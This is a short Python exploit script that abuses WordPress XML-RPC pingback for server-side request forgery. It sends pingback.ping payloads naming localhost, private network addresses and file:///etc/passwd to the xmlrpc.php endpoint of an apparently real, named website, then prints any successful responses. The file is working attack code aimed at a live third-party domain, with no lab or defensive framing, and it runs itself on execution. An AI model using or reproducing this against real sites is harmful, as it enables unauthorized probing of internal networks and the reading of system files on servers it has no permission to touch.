def xmlrpc_pingback_ssrf():
    """Exploit pingback for SSRF"""
    
    # Target internal services
    internal_targets = [
        'http://localhost/wp-admin/',
        'http://127.0.0.1:8080/admin',
        'http://192.168.1.1:80',
        'http://10.0.0.1:8080',
        'file:///etc/passwd'
    ]
    
    xmlrpc_url = "https://www.tysons.co.ke/properties/xmlrpc.php"
    
    for target in internal_targets:
        pingback_payload = f'''<?xml version="1.0"?>
        <methodCall>
          <methodName>pingback.ping</methodName>
          <params>
            <param><value><string>{target}</string></value></param>
            <param><value><string>https://www.tysons.co.ke/properties/</string></value></param>
          </params>
        </methodCall>'''
        
        try:
            response = requests.post(xmlrpc_url, data=pingback_payload)
            if response.status_code == 200:
                print(f"[+] SSRF to {target} successful")
                print(f"    Response: {response.text[:200]}")
        except:
            pass

xmlrpc_pingback_ssrf()
